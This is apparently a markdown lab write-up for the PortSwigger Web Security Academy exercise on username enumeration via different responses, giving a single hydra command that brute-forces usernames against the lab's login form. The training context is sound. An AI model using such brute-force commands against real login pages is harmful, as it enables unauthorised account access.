## APPRENTICE

<details>
<summary>

### Lab: [Username enumeration via different responses](https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses)

</summary>

***This lab is vulnerable to username enumeration and password brute-force attacks. It has an account with a predictable username and password, which can be found in the following wordlists:***

- ***[Candidate usernames](https://portswigger.net/web-security/authentication/auth-lab-usernames)***
- ***[Candidate passwords](https://portswigger.net/web-security/authentication/auth-lab-passwords)***

***To solve the lab, enumerate a valid username, brute-force this user's password, then access their account page.***
    
    1. 
        ```sh
        hydra -V -I -L usernames.txt -p meow uuid.web-security-academy.net https-post-form "/login:username=^USER^&password=meow:Invalid username" 
        ```

</details>
